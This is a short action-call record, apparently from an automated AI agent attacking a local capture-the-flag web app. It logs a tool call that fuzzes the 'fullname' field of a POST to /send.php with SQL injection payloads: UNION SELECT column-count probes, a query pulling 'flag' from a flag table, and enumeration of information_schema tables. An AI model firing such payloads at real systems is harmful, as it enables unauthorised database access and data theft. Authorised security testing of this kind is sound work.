# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"ORDER BY 已阴性，完成 UNION 回显/列数尝试后收口 union-order-by","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":5,"exclude-size":"18568","fuzztag":true,"max-body-size":500,"max-requests":30,"packet":"POST /send.php HTTP/1.1\r\nHost: 127.0.0.1:33084\r\nContent-Type: application/x-www-form-urlencoded\r\nConnection: close\r\n\r\nfullname={{params(p)}}\u0026email=e@t.com\u0026phone=1\u0026subject=s\u0026message=9","redirect-times":0,"timeout":20,"variables":{"p":["1 UNION SELECT 1,2,3,4,5,6,7,8-- -","1 UNION SELECT 1,2,3,4,5,6,7,8,9,10,11,12-- -","1' UNION SELECT 1,2,3,4,5,6,7,8-- -","1' UNION SELECT NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL-- -","1 UNION SELECT flag,2,3,4,5,6,7,8 FROM flag-- -","1 UNION SELECT 1,group_concat(table_name),3,4,5,6,7,8 FROM information_schema.tables-- -"]}},"identifier":"union_columns_probe"}
```

